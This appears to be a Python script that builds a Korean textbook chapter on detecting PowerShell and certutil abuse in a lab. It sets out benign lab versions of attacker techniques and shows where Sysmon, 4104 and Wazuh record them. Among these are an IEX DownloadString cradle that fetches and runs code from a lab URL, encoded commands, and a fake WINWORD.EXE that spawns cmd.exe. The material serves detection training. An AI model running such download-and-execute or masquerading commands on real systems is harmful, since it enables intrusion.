"""REV02 chapter 5 (book 2): PowerShell and abuse of normal programs. Every output quoted here was measured on the
xoc-core VM (192.168.0.37, release xocrange-core-20261206-d10e5a1, 2026-12-07 00:08 KST). Measurements and incidents
are in editorial/rev02/chapter05-measure.md, the plan in chapter05-plan.md."""
from rev02_common import *
b=Chapter(5,'PowerShell과 정상 프로그램 악용');c=b.command
fig=lambda name,cap:image(f'assets/figures/rev02/chapter05/{name}.png',cap)
from chapter05_screens import screen, ref
RELEASE='xocrange-core-20261206-d10e5a1'
WPS='Windows 실습 PC · 관리자 PowerShell';DISC='독자 PC · Discover';SIEM='siem 컨테이너 · 셸'
SYS="Get-WinEvent -FilterHashtable @{ LogName='Microsoft-Windows-Sysmon/Operational';"
PSO="Get-WinEvent -FilterHashtable @{ LogName='Microsoft-Windows-PowerShell/Operational';"
URL='http://10.20.32.80:8080/book2-ch05-lab.ps1'
ENC='VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABiAG8AbwBrADIALQBjAGgAMAA1AC0AZQBuAGMAbwBkAGUAZAA='

b.section('5장  PowerShell과 정상 프로그램 악용',
 p('침입자는 자기 도구를 가져오기보다 Windows에 이미 있는 프로그램을 쓰는 경우가 많다. PowerShell, certutil.exe, cmd.exe는 모든 Windows에 있고 서명도 정상이다. 파일 이름이나 서명만 보면 관리 작업과 구분되지 않는다.'),
 p('이 장에서는 침입자가 자주 쓰는 형태 다섯 가지를 실습용 문구로 재현한다. 인코딩한 명령, 다운로드한 문자열의 실행, 의심 문자열이 든 스크립트 블록, certutil로 파일 복원, 정상 프로그램 이름을 쓴 실행 파일이다. 각각 Sysmon 1의 명령 줄과 PowerShell 4104의 스크립트 블록 중 어디에 무엇이 남는지 비교한다.'),
 h('학습 목표'),ul('Sysmon 1의 CommandLine과 4104의 ScriptBlockText를 비교하고 인코딩된 명령을 복원한다.','다운로드 시도를 Windows의 Sysmon 3과 웹 서버의 접근 로그 양쪽에서 확인하고 주소 차이를 설명한다.','4104의 ProcessId로 Sysmon 1의 프로세스를 찾고, 경보가 없는 4104를 archives에서 찾는다.','이름이 정상 프로그램과 같은 실행 파일을 경로, 서명, 부모 · 자식 ProcessGuid로 판단한다.'),
 fig('roadmap','도식 5-1. 5장 학습 순서.'),
 h('준비와 완료 기준'),
 table(['항목','내용'],[
 ['실행 위치','Windows 실습 PC의 관리자 PowerShell과 이벤트 뷰어, siem 컨테이너 셸, 독자 PC의 Discover'],
 ['선행 조건','4장을 마쳤다. Core가 '+RELEASE+' 이상이다.'],
 ['소요 시간','약 50분'],
 ['완료 기준','5.8의 원상복구 점검표를 모두 확인한다.'],
 ['결과가 다를 때','각 절의 "결과가 다를 때"와 부록 B를 따른다.']],[29,98]),
 box('field','이 장의 명령은 모두 문구 하나를 출력하거나 실습 폴더에 작은 파일을 만든다. 내려받는 스크립트는 web 서버에 없다(404). Defender는 켠 채로 진행한다.'),
 brk=True,level='chapter')

b.section('5.1  실습 전 기준값',
 p('1장 1.6과 같이 Windows 화면에서 관리자 PowerShell을 연다. 이 장의 명령은 모두 이 창 하나에서 실행한다. 5.2부터 쓰는 변수 $dir, $start, $encoded가 이 창에 남아 있어야 한다.'),
 c('hostname\nwhoami.exe\n$PSVersionTable.PSVersion\nGet-Service WazuhSvc,Sysmon64 | Format-Table Name,Status,StartType','컴퓨터 이름, 실행 계정, PowerShell 버전, 두 센서의 상태를 확인한다.','$PSVersionTable은 지금 PowerShell의 버전 정보를 담은 자동 변수이다.','OFFICE-WIN01, office-win01\\docker, 5.1.26100.9444가 나오고 두 서비스가 Running, Automatic이다.',where=WPS),
 c("Get-ItemProperty 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging' |\n  Format-List EnableScriptBlockLogging\nGet-WinEvent -ListLog 'Microsoft-Windows-PowerShell/Operational' |\n  Format-List LogName,IsEnabled,MaximumSizeInBytes\nGet-ExecutionPolicy -List",'스크립트 블록 로깅 정책, PowerShell 로그 채널, 실행 정책을 확인한다.','첫 명령은 그룹 정책이 쓰는 레지스트리 값을 읽는다. Get-WinEvent -ListLog는 채널의 설정을, Get-ExecutionPolicy -List는 범위별 실행 정책을 출력한다.','EnableScriptBlockLogging 1, IsEnabled True, MaximumSizeInBytes 15728640(15 MB)이다. 실행 정책은 다섯 범위 모두 Undefined이다.',where=WPS),
 table(['설정','이 PC의 값','뜻'],[
 ['스크립트 블록 로깅','1(켜짐)','PowerShell이 실행하는 모든 코드 블록을 4104로 남긴다'],
 ['PowerShell/Operational','켜짐 · 15 MB','4104가 기록되는 채널. 에이전트가 이 채널을 읽는다'],
 ['실행 정책','모두 Undefined','스크립트 파일 실행 제한. 보안 경계가 아니다']],[40,30,57]),
 p('스크립트 블록 로깅이 꺼진 PC에서도 PowerShell은 의심 문자열이 든 블록을 수준 Warning으로 남긴다. 나머지 블록은 남지 않는다. 이 PC는 Core가 정책으로 로깅을 켰으므로 모든 블록이 남는다. 실행 정책은 -Command나 -EncodedCommand로 넘긴 명령을 막지 않는다.'),
 c("Test-Path C:\\Windows\\Temp\\book2_ch05\nTest-Path 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe'\nGet-MpComputerStatus |\n  Format-List RealTimeProtectionEnabled,IsTamperProtected,AntivirusSignatureVersion",'작업 폴더가 비어 있는지, C# 컴파일러가 있는지, Defender 상태를 확인한다.','csc.exe는 .NET Framework에 들어 있는 C# 컴파일러이다. 5.6에서 실습용 실행 파일을 만든다.','False, True가 나오고 Defender 두 값이 True이다. 책의 실행에서 서명 버전은 1.437.1.0이었다.',where=WPS),
 c("$dir = 'C:\\Windows\\Temp\\book2_ch05'\n$start = Get-Date\nNew-Item -ItemType Directory -Path $dir | Format-List FullName,CreationTime",'작업 폴더 경로와 실습 시작 시각을 변수에 넣고 폴더를 만든다.','$start는 이후 Get-WinEvent에서 이 시각 뒤의 기록만 고르는 데 쓴다. New-Item -ItemType Directory는 폴더를 만든다.','FullName C:\\Windows\\Temp\\book2_ch05와 지금 시각이 나온다.',where=WPS),
 p('web 서버(10.20.32.80)는 Windows 실습 PC에서 8080 포트로만 닿는다. 실습망의 IPS가 이 PC에서 web 서버로 가는 연결 중 8080만 허용한다. 80과 443은 닿지 않는다. 5.3의 다운로드는 8080을 쓴다.'))

b.section('5.2  인코딩된 명령',
 p('powershell.exe의 -EncodedCommand 옵션은 Base64로 바꾼 명령을 받는다. 원래 용도는 따옴표나 특수 문자가 많은 명령을 안전하게 넘기는 것이다. 침입자는 명령 줄만 보고 내용을 알 수 없게 하려고 쓴다.'),
 p('Base64는 바이트를 영문자, 숫자, +, /의 64글자로 바꾸는 표기법이다. 암호화가 아니다. 누구나 원래 값으로 되돌릴 수 있다. PowerShell은 명령 문자열을 UTF-16LE(Windows의 Unicode) 바이트로 바꾼 뒤 Base64로 쓴다. 그래서 영문 명령의 Base64에는 A가 자주 끼어 있다.'),
 box('predict','명령 줄에는 Base64 문자열만 있다. Sysmon 1과 4104 중 어느 기록에서 원래 명령을 읽을 수 있을까?'),
 c("$text = 'Write-Output book2-ch05-encoded'\n$bytes = [Text.Encoding]::Unicode.GetBytes($text)\n$encoded = [Convert]::ToBase64String($bytes)\n$encoded",'실습용 명령을 Base64로 바꾼다.','[Text.Encoding]::Unicode.GetBytes는 문자열을 UTF-16LE 바이트로, [Convert]::ToBase64String은 바이트를 Base64 문자열로 바꾼다.','아래 값이 나온다.',where=WPS),
 code(ENC),
 c('powershell.exe -NoProfile -EncodedCommand $encoded','인코딩한 명령을 새 PowerShell로 실행한다.','-NoProfile은 개인 설정 스크립트를 읽지 않는다. -EncodedCommand 뒤에 Base64 문자열을 준다.','book2-ch05-encoded가 출력된다.',where=WPS),
 c('[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($encoded))','Base64 문자열을 원래 명령으로 되돌린다.','C05-05의 반대 순서이다. 조사할 때는 명령 줄에서 복사한 문자열을 $encoded 자리에 작은따옴표로 넣는다.','Write-Output book2-ch05-encoded가 나온다.',where=WPS),
 h('Sysmon 1과 4104 비교'),
 p('이벤트 뷰어에서 Sysmon Operational의 필터를 Event IDs 1로 두고 C05-06 시각의 powershell.exe를 선택한다.'),
 screen('ev-s1-encoded','Sysmon 1 · -EncodedCommand로 시작한 PowerShell.'),
 table(['항목','값','읽는 법'],[
 ['ProcessId','1236','이 PowerShell의 프로세스 번호. 4104와 이을 때 쓴다'],
 ['CommandLine','… -NoProfile -EncodedCommand VwByAGkA…','명령 줄에는 Base64만 있다'],
 ['ParentImage','…\\powershell.exe(ProcessId 8688)','관리자 PowerShell 창이 실행했다'],
 ['User(설명 안)','OFFICE-WIN01\\Docker','프로세스를 실행한 계정'],
 ['User(아래 머리글)','SYSTEM','기록을 쓴 Sysmon 서비스의 계정. 실행 계정이 아니다']],[34,46,47]),
 c(SYS+" Id=1; StartTime=$start } |\n  Where-Object Message -like '*-EncodedCommand*' |\n  Format-Table TimeCreated,RecordId -AutoSize",'-EncodedCommand가 들어간 프로세스 생성 기록을 찾는다.','Where-Object Message -like는 메시지에 지정한 글자가 있는 기록만 남긴다. -like는 대소문자를 구분하지 않는다.','한 줄이 나온다. 책의 실행에서는 23293이었다. 5.4를 마친 뒤 다시 실행하면 한 줄이 더 나온다.',where=WPS),
 c(PSO+" Id=4104; StartTime=$start } |\n  Where-Object Message -like '*book2-ch05-encoded*' |\n  Format-Table TimeCreated,RecordId,ProcessId,LevelDisplayName -AutoSize",'같은 문구가 들어간 스크립트 블록 기록을 찾는다.','4104는 PowerShell이 실행하려고 컴파일한 코드 블록이다. ProcessId는 그 블록을 실행한 PowerShell의 프로세스 번호이다.','두 줄이 나온다.',where=WPS),
 code('TimeCreated           RecordId ProcessId LevelDisplayName\n-----------           -------- --------- ----------------\n12/7/2026 12:08:28 AM     1661      1236 Verbose\n12/7/2026 12:08:27 AM     1657      8688 Verbose'),
 p('1657은 관리자 창(8688)에서 C05-05를 입력한 블록이다. 1661은 ProcessId 1236, 즉 C05-06이 시작한 PowerShell이 실행한 블록이고 내용은 Write-Output book2-ch05-encoded이다. 4104에는 Base64를 풀어낸 뒤의 명령이 남는다. 4104의 ProcessId가 Sysmon 1의 ProcessId와 같으므로 두 기록을 이을 수 있다.'),
 h('Discover에서 확인'),
 c('agent.name:"office-win01" and rule.id:"92057"','인코딩된 명령을 실행한 PowerShell 경보를 찾는다.','규칙 ID 하나로 고른다.','C05-06 시각에 한 건이 나온다. 5.4를 마친 뒤에는 두 건이다.',where=DISC,prefix='Q'),
 screen('discover-92057','92057 경보 두 건(5.4까지 마친 뒤).'),
 screen('discover-92057-fields','C05-06의 92057 · Sysmon 1의 필드.',110),
 p('92057(Powershell.exe spawned a powershell process which executed a base64 encoded command)은 수준 12이다. 부모와 자식이 모두 powershell.exe이고 명령 줄에 -EncodedCommand가 있으면 난다. 같은 시각에 91809(Powershell script may be using Base64 decoding method, 수준 10)도 났다. 이것은 관리자 창에서 입력한 FromBase64String 블록(C05-07)의 4104에 대한 경보이다. 책의 실행에서는 C05-05~C05-07을 한 블록으로 실행해 4104 1657 하나에 경보가 났다.'),
 table(['기록','보이는 내용','Wazuh'],[
 ['Sysmon 1 23293','-EncodedCommand VwByAGkA…','92057 · 수준 12'],
 ['4104 1657(관리자 창)','ToBase64String · FromBase64String 코드','91809 · 수준 10'],
 ['4104 1661(새 PowerShell)','Write-Output book2-ch05-encoded','경보 없음']],[40,52,35]),
 p('명령 줄은 Base64를 그대로 보여 주고, 4104는 복원된 명령을 보여 준다. 경보는 인코딩했다는 사실을 알려 주지만 무엇을 실행했는지는 4104 1661이나 C05-07의 복원으로 확인한다.'),
 h('결과가 다를 때'),
 p('C05-06이 오류 없이 아무것도 출력하지 않으면 $encoded가 비어 있는 것이다. C05-05를 같은 창에서 다시 실행한다. 4104가 없으면 C05-02의 EnableScriptBlockLogging 값을 확인한다.'))

b.section('5.3  내려받은 문자열 실행',
 p('IEX는 Invoke-Expression의 별칭이다. 문자열을 PowerShell 코드로 실행한다. Net.WebClient의 DownloadString은 URL의 내용을 문자열로 읽는다. 둘을 합치면 파일을 디스크에 저장하지 않고 웹에서 받은 코드를 바로 실행한다. 침입자가 첫 단계 스크립트를 실행할 때 흔히 쓰는 한 줄이다.'),
 p('이 실습의 URL에는 파일이 없다. 요청은 web 서버까지 가지만 404를 받고 실행할 코드는 없다. 기록이 어디에 남는지만 본다.'),
 c('powershell.exe -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString(\''+URL+'\')"\n$LASTEXITCODE','새 PowerShell에서 web 서버의 스크립트를 내려받아 실행하려고 한다.','-Command 뒤의 큰따옴표 안이 새 PowerShell이 실행할 명령이다. New-Object Net.WebClient는 웹 요청 객체를 만든다. $LASTEXITCODE는 마지막 외부 프로그램의 종료 코드이다. 첫 줄은 한 줄로 입력한다.','빨간 오류 Exception calling "DownloadString" with "1" argument(s): "The remote server returned an error: (404) Not Found."가 나오고 종료 코드는 1이다.',where=WPS),
 p('이벤트 뷰어의 Sysmon 1에서 C05-10 시각의 powershell.exe를 선택한다.'),
 screen('ev-s1-iex','Sysmon 1 · IEX를 실행한 PowerShell.'),
 p('CommandLine에 URL을 포함한 명령 전체가 그대로 있다. 인코딩하지 않았기 때문이다. ProcessId는 1968, 부모는 관리자 창(8688)이다. 이 프로세스는 웹 연결도 만들었다.'),
 c(SYS+" Id=3; StartTime=$start } |\n  Where-Object Message -like '*DestinationPort: 8080*' |\n  Format-List TimeCreated,RecordId,Message",'8080 포트로 나간 연결 기록을 찾는다.','Sysmon 3은 네트워크 연결이다. 이 PC의 Sysmon 설정은 PowerShell 등 정해진 프로그램의 연결만 남긴다.','한 건이 나온다. 아래는 필요한 줄만 옮겼다.',where=WPS),
 code('RecordId    : 23398\nMessage     : Network connection detected:\n              UtcTime: 2026-12-06 15:08:34.841\n              ProcessGuid: {1b387ab5-7a72-6b15-9503-000000000500}\n              ProcessId: 1968\n              Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n              User: OFFICE-WIN01\\Docker\n              SourceIp: 172.30.70.2\n              SourcePort: 50620\n              DestinationIp: 10.20.32.80\n              DestinationPort: 8080'),
 p('ProcessGuid가 Sysmon 1의 ProcessGuid와 같다. 같은 프로세스가 만든 연결이다. 이 연결에는 Wazuh 경보가 없다.'),
 h('4104와 경보'),
 c('agent.name:"office-win01" and rule.id:"91837"','IEX 블록 경보를 찾는다.','규칙 ID 하나로 고른다.','C05-10 시각에 한 건이 있다. 펼쳐서 scriptBlockText를 본다.',where=DISC,prefix='Q'),
 screen('discover-91837-fields','91837 · 4104 1667의 필드.',110),
 p('91837(Powershell executed "Get-Content -Stream or Invoke-Expresion", 수준 4)은 4104의 ScriptBlockText에서 IEX를 찾는 규칙이다. 규칙 설명의 Expresion은 Wazuh 규칙의 원래 철자이다. processID 1968이 Sysmon 1과 같다. 책의 실행에서는 저자가 측정에 쓴 도구도 iex를 써서 같은 규칙이 몇 건 더 났다. 독자의 실행에서는 C05-10의 한 건이다.'),
 h('web 서버 쪽 기록'),
 p('요청을 받은 web 서버의 Apache 접근 로그는 Core의 Manager가 직접 읽는다. 경보의 agent.name은 office-win01이 아니라 xoc-manager이다.'),
 c('rule.id:"31101" and data.srcip:"10.20.70.10"','web 서버의 404 응답 경보를 찾는다.','data.srcip는 접근 로그의 요청 주소이다. 10.20.70.10은 실습망에서 본 Windows 실습 PC의 주소이다.','한 건이 나온다. 31101(Web server 400 error code., 수준 5)이다.',where=DISC,prefix='Q'),
 screen('discover-31101','web 서버의 404 경보.'),
 screen('discover-31101-fields','31101 · Apache 접근 로그의 필드.',110),
 code('10.20.70.10 - - [06/Dec/2026:15:08:36 +0000] "GET /book2-ch05-lab.ps1 HTTP/1.1" 404 236 "-" "-"'),
 p('접근 로그 한 줄이다. 요청 주소, 시각(UTC), 메서드와 경로, 응답 코드 404, 응답 크기 236바이트, Referer와 User-Agent가 차례로 있다. Net.WebClient는 User-Agent를 보내지 않아 "-"로 남았다. 같은 요청에 ModSecurity 규칙 920350(Host 헤더가 숫자 IP)이 걸려 119671(수준 5)도 났다.'),
 fig('nat','도식 5-2. 같은 연결의 양쪽 주소.'),
 p('Windows 안에서 본 출발 주소는 172.30.70.2이고, web 서버가 본 주소는 10.20.70.10이다. Windows 실습 PC는 컨테이너 안의 가상 PC이므로 실습망으로 나갈 때 주소가 바뀐다. 두 기록은 시각(15:08:34~36 UTC), 목적지 포트 8080, 경로로 잇는다.'),
 h('결과가 다를 때'),
 p('오류가 (404)가 아니라 Unable to connect to the remote server이면 8080 대신 다른 포트를 썼거나 web 서버가 멈춘 것이다. URL을 확인하고 부록 B의 실습망 점검을 따른다.'))

b.section('5.4  스크립트 블록과 프로세스 연결',
 p('PowerShell 안에서 powershell.exe -Command 뒤에 중괄호 블록을 주면, PowerShell이 그 블록을 스스로 Base64로 바꿔 새 PowerShell에 넘긴다. 독자는 인코딩하지 않았지만 명령 줄에는 Base64가 남는다.'),
 p('VirtualAlloc은 프로세스 메모리를 확보하는 Windows API 이름이다. 메모리에 코드를 올려 실행하는 공격 스크립트에 자주 나온다. 이 실습은 그 글자를 변수에 넣고 출력만 한다.'),
 box('predict','블록에는 VirtualAlloc이라는 글자만 있고 API를 부르지 않는다. 4104의 수준은 무엇일까? Wazuh 경보는 날까?'),
 c("powershell.exe -NoProfile -Command { $api = 'VirtualAlloc'; Write-Output ('book2-ch05-scriptblock ' + $api) }",'의심 문자열이 든 블록을 새 PowerShell로 실행한다.','중괄호는 스크립트 블록이다. 새 PowerShell은 블록을 실행하고 결과를 돌려준다. 한 줄로 입력한다.','book2-ch05-scriptblock VirtualAlloc이 출력된다.',where=WPS),
 c(PSO+" Id=4104; StartTime=$start } |\n  Where-Object Message -like '*VirtualAlloc*' |\n  Format-Table TimeCreated,RecordId,ProcessId,LevelDisplayName -AutoSize",'VirtualAlloc이 든 스크립트 블록 기록을 찾는다.','C05-09와 같은 형식이다.','두 줄이 모두 Warning이다.',where=WPS),
 code('TimeCreated           RecordId ProcessId LevelDisplayName\n-----------           -------- --------- ----------------\n12/7/2026 12:08:40 AM     1678      6720 Warning\n12/7/2026 12:08:35 AM     1674      8688 Warning'),
 p('1674는 관리자 창에서 C05-12를 입력한 블록, 1678은 새 PowerShell(6720)이 실행한 블록이다. 다른 4104는 모두 Verbose였다. PowerShell은 VirtualAlloc 같은 글자가 든 블록을 스스로 Warning으로 남긴다. 글자만 보므로 C05-13 자신도 Warning으로 남는다. 같은 명령을 다시 실행하면 그 기록이 한 줄 더 나온다.'),
 screen('ev-4104-virtualalloc','4104 · 수준 Warning인 스크립트 블록.'),
 table(['항목','값','읽는 법'],[
 ['Level','Warning','PowerShell이 의심 문자열로 표시했다'],
 ['ScriptBlock ID','7d89efc1-a0ee-456d-abe7-a19f3c6c4bc0','블록 하나의 ID. 긴 블록이 여러 기록으로 나뉘면 같은 ID를 쓴다'],
 ['Creating Scriptblock text (1 of 1)','한 기록에 블록 전체','2 of 3 같은 표시가 있으면 나머지 기록을 모아 읽는다'],
 ['ProcessId(Details 탭 System)','6720','블록을 실행한 PowerShell']],[44,44,39]),
 p('Sysmon 1에서 ProcessId 6720을 찾으면 23401이다. 명령 줄은 아래와 같다.'),
 code('"C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -encodedCommand\n  IAAkAGEAcABpACAAPQAgACcAVgBpAHIAdAB1AGEAbABBAGwAbABvAGMAJwA7ACAA… -inputFormat xml -outputFormat xml'),
 p('-inputFormat xml -outputFormat xml은 PowerShell이 블록을 넘길 때 붙이는 옵션이다. C05-07의 방법으로 풀면 블록 원문이 나온다. 이 Sysmon 1에도 92057(수준 12)이 났다. Q05-01의 두 번째 경보이다.'),
 h('경보가 없는 4104 찾기'),
 c('agent.name:"office-win01" and data.win.system.eventID:"4104"\n  and data.win.system.eventRecordID:"1678"','Warning인 4104 1678의 경보를 찾는다.','이벤트 ID와 기록 번호로 고른다. 한 줄로 입력한다.','No Results가 나온다.',where=DISC,prefix='Q'),
 screen('discover-1678','4104 1678 검색 결과 없음.'),
 p('수준 Warning이어도 Wazuh 경보가 아니다. Wazuh에는 VirtualAlloc 같은 글자를 찾는 4104 규칙이 있지만 이 블록과 일치하지 않았다. 4장의 4697과 같이 archives에서 찾는다. C01-02로 siem 컨테이너 셸에 들어간다. 기록 번호는 C05-13에서 본 값으로 바꾼다.'),
 c("grep -rh '\"eventRecordID\":\"1678\"' /var/ossec/logs/archives/ \\\n  | grep office-win01 | grep '\"eventID\":\"4104\"' \\\n  | head -n 1 | python3 -m json.tool\nexit",'Manager가 받은 4104 1678을 archives에서 찾는다.','4장 C04-08과 같은 형식이다.','system에 아래 값이 있고 rule 항목이 없다.',where=SIEM),
 code('                "eventID": "4104",\n                "level": "3",\n                "eventRecordID": "1678",\n                "processID": "6720",\n                "severityValue": "WARNING",\n...\n            "eventdata": {\n                "scriptBlockText": " $api = \'VirtualAlloc\'; Write-Output (\'book2-ch05-scriptblock \' + $api)",\n                "scriptBlockId": "7d89efc1-a0ee-456d-abe7-a19f3c6c4bc0"\n            }'),
 p('level 3이 Warning이다(4는 Information, 5는 Verbose). Discover에서 경보가 없다고 기록이 없는 것이 아니다. 4104는 에이전트가 모두 보내고 Manager가 archives에 남긴다.'),
 fig('layers','도식 5-3. 세 실습에서 Sysmon 1, 4104, 경보가 보여 주는 것.'),
 box('blind','4104는 PowerShell 엔진을 거친 코드만 남긴다. cmd.exe나 certutil.exe 같은 다른 프로그램의 동작은 4104에 없다. 그것은 Sysmon 1의 명령 줄로 본다.'))

b.section('5.5  certutil로 파일 복원',
 p('certutil.exe는 인증서를 관리하는 Windows 기본 도구이다. -decode 옵션은 Base64 파일을 원래 바이트로 되돌린다. 침입자는 Base64로 감싼 파일을 들여와 certutil로 풀어 실행 파일을 만든다. 서명된 Microsoft 프로그램이므로 실행 자체는 의심받지 않는다.'),
 p('이 실습은 실행 파일 대신 문구 book2-ch05-file을 Base64 파일로 만들고 certutil로 푼다.'),
 c("$plain = [Text.Encoding]::ASCII.GetBytes('book2-ch05-file')\n[Convert]::ToBase64String($plain) |\n  Set-Content -LiteralPath \"$dir\\p.b64\" -Encoding ASCII\nGet-Content -LiteralPath \"$dir\\p.b64\"",'문구를 Base64로 바꿔 p.b64 파일에 쓴다.','이번에는 ASCII 바이트를 쓴다. Set-Content는 파일에 쓰고 Get-Content는 읽는다. -LiteralPath는 경로의 특수 문자를 해석하지 않는다.','Ym9vazItY2gwNS1maWxl이 나온다.',where=WPS),
 c("certutil.exe -decode \"$dir\\p.b64\" \"$dir\\p.txt\"\nGet-Content -LiteralPath \"$dir\\p.txt\"\nGet-FileHash -LiteralPath \"$dir\\p.txt\" -Algorithm SHA256 | Format-List Hash",'certutil로 Base64 파일을 풀고 결과와 해시를 확인한다.','-decode 뒤에 입력 파일과 출력 파일을 쓴다. Get-FileHash는 파일의 해시를 계산한다.','아래와 같다.',where=WPS),
 code('Input Length = 22\nOutput Length = 15\nCertUtil: -decode command completed successfully.\nbook2-ch05-file\n\nHash : DBF99CE9604DA7C47846FC02E9C91517341E3DF600631388B936A360FDB79171'),
 p('입력 22바이트(Base64 20글자와 줄 끝)가 15바이트 문구로 풀렸다. 해시는 사건 노트에 적는다. 같은 파일이 다른 곳에서 발견되면 해시로 비교한다.'),
 screen('ev-s1-certutil','Sysmon 1 · certutil -decode.'),
 table(['항목','값','읽는 법'],[
 ['Image','C:\\Windows\\System32\\certutil.exe','정상 위치의 Microsoft 프로그램'],
 ['OriginalFileName','CertUtil.exe','파일 안에 기록된 원래 이름'],
 ['CommandLine','… -decode …\\p.b64 …\\p.txt','무엇을 어디로 풀었는가'],
 ['ParentImage','…\\powershell.exe','PowerShell이 실행했다']],[30,50,47]),
 p('같은 시각의 Sysmon 11은 파일 생성이다. 23417은 PowerShell이 만든 p.b64, 23419는 certutil이 만든 p.txt이다. 프로그램, 입력 파일, 출력 파일이 세 기록으로 이어진다.'),
 c('agent.name:"office-win01" and rule.id:"92073"','certutil 복원 경보를 찾는다.','규칙 ID 하나로 고른다.','한 건이 나온다.',where=DISC,prefix='Q'),
 screen('discover-92073-fields','92073 · certutil -decode의 필드.',110),
 p('92073(Powershell executing certutil to decode a file)은 수준 6이다. 부모가 PowerShell이고 명령 줄에 -decode가 있으면 난다. Defender는 이 동작을 막지 않았다. 풀린 내용이 문구였기 때문이다. 실제 사건에서는 출력 파일의 해시와 그 파일의 이후 실행(Sysmon 1의 Image)을 함께 본다.'),
 h('결과가 다를 때'),
 p('certutil이 DecodeFile returned The system cannot find the file specified.이면 $dir이 비어 있다. C05-04를 같은 창에서 다시 실행한다. Defender가 p.txt를 지웠다면 Windows Defender/Operational의 1116을 확인하고 내용을 사건 노트에 적는다.'))

b.section('5.6  정상 프로그램 이름의 실행 파일',
 p('침입자는 자기 프로그램에 WINWORD.EXE, svchost.exe 같은 정상 이름을 붙인다. 프로세스 목록이나 경보의 이름 칸만 보면 정상처럼 보인다. 이것을 위장(masquerading)이라고 한다.'),
 p('이 실습은 C# 코드 몇 줄을 컴파일해 WINWORD.EXE라는 실행 파일을 만든다. 이 파일은 cmd.exe를 실행해 문구 하나를 출력하고 끝난다. Word 문서의 매크로가 명령 창을 여는 상황과 부모 · 자식 관계가 같다.'),
 c("@'\nusing System.Diagnostics;\nclass LabParent {\n  static void Main() {\n    var p = new ProcessStartInfo();\n    p.FileName = @\"C:\\Windows\\System32\\cmd.exe\";\n    p.Arguments = \"/d /c echo book2-ch05-child\";\n    p.UseShellExecute = false;\n    using (var child = Process.Start(p)) {\n      child.WaitForExit();\n    }\n  }\n}\n'@ | Set-Content -LiteralPath \"$dir\\w.cs\" -Encoding ASCII",'cmd.exe를 실행하는 C# 코드를 w.cs 파일로 쓴다.',"@'와 '@ 사이는 여러 줄 문자열이다. 마지막 '@는 줄 맨 앞에 있어야 한다. 코드는 cmd.exe /d /c echo book2-ch05-child를 실행하고 끝날 때까지 기다린다.",'출력이 없다. 프롬프트가 다시 나온다.',where=WPS),
 c("$csc = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe'\n& $csc /nologo \"/out:$dir\\WINWORD.EXE\" \"$dir\\w.cs\"\nGet-Item -LiteralPath \"$dir\\WINWORD.EXE\" | Format-List FullName,Length\nGet-AuthenticodeSignature -LiteralPath \"$dir\\WINWORD.EXE\" | Format-List Status",'w.cs를 WINWORD.EXE로 컴파일하고 크기와 서명을 확인한다.','&는 변수에 든 경로의 프로그램을 실행한다. /out:은 출력 파일이다. Get-AuthenticodeSignature는 디지털 서명 상태를 출력한다.','Length 4096, Status NotSigned이다.',where=WPS),
 c("& \"$dir\\WINWORD.EXE\"\n$LASTEXITCODE",'만든 WINWORD.EXE를 실행한다.','경로를 큰따옴표로 묶고 &로 실행한다.','book2-ch05-child와 0이 나온다.',where=WPS),
 c(SYS+" Id=1; StartTime=$start } |\n  Where-Object Message -like '*Image: C:\\Windows\\Temp\\book2_ch05\\WINWORD.EXE*' |\n  Format-Table TimeCreated,RecordId -AutoSize",'WINWORD.EXE가 실행된 기록과 WINWORD.EXE가 부모인 기록을 찾는다.','Sysmon 1 메시지의 Image 줄과 ParentImage 줄이 모두 이 글자를 포함한다.','같은 초에 두 줄이 나온다. 책의 실행에서는 23437과 23439였다.',where=WPS),
 p('23437은 WINWORD.EXE 자신, 23439는 WINWORD.EXE가 실행한 cmd.exe이다. 이벤트 뷰어에서 23439를 선택한다.'),
 screen('ev-s1-winword-cmd','Sysmon 1 · WINWORD.EXE가 실행한 cmd.exe.'),
 table(['항목','23437 WINWORD.EXE','23439 cmd.exe'],[
 ['Image','C:\\Windows\\Temp\\book2_ch05\\WINWORD.EXE','C:\\Windows\\System32\\cmd.exe'],
 ['ProcessId · ProcessGuid','7312 · {…-7a83-6b15-9a03-…}','4916 · {…-7a83-6b15-9b03-…}'],
 ['Parent','powershell.exe 8688','WINWORD.EXE 7312 · {…-9a03-…}'],
 ['Company · 서명','- · NotSigned','Microsoft Corporation'],
 ['CommandLine','"…\\WINWORD.EXE"','cmd.exe /d /c echo book2-ch05-child']],[30,50,47]),
 fig('tree','도식 5-4. 부모와 자식을 ProcessGuid로 잇는다.'),
 p('진짜 Word는 C:\\Program Files 아래에 있고 Microsoft 서명이 있다. 이 파일은 임시 폴더에 있고 Company가 비었고 서명이 없다. 프로세스 번호는 프로세스가 끝나면 다른 프로세스에 다시 쓰일 수 있다. ProcessGuid는 Sysmon이 프로세스마다 새로 만드는 값이므로 23439의 ParentProcessGuid {…-9a03-…}가 23437의 ProcessGuid와 같다는 것이 정확한 연결이다.'),
 h('Discover에서 확인'),
 c('agent.name:"office-win01" and rule.id:("92217" or "92066" or "92052")','실행 파일 생성, 위장 실행, 비정상 부모의 cmd.exe 경보를 찾는다.','괄호 안의 or로 규칙 ID 세 개를 고른다.','세 건이 나온다.',where=DISC,prefix='Q'),
 screen('discover-winword','WINWORD.EXE 실습의 경보 세 건.'),
 screen('discover-92052-fields','92052 · cmd.exe의 필드.',110),
 table(['규칙','수준','원본','설명'],[
 ['92217','6','Sysmon 11 23426','csc가 Windows 폴더 아래에 실행 파일을 만들었다'],
 ['92066','4','Sysmon 1 23437','WINWORD.EXE가 의심스러운 위치에서 실행되었다'],
 ['92052','4','Sysmon 1 23439','비정상 프로세스가 명령 창을 실행했다']],[16,12,32,67]),
 p('세 경보 모두 수준이 낮다. 하지만 셋을 이으면 "임시 폴더에 실행 파일이 생겼고, 그 파일이 Word 이름으로 실행되었고, 명령 창을 열었다"는 순서가 된다. 하나씩 보면 놓치기 쉽다.'),
 h('결과가 다를 때'),
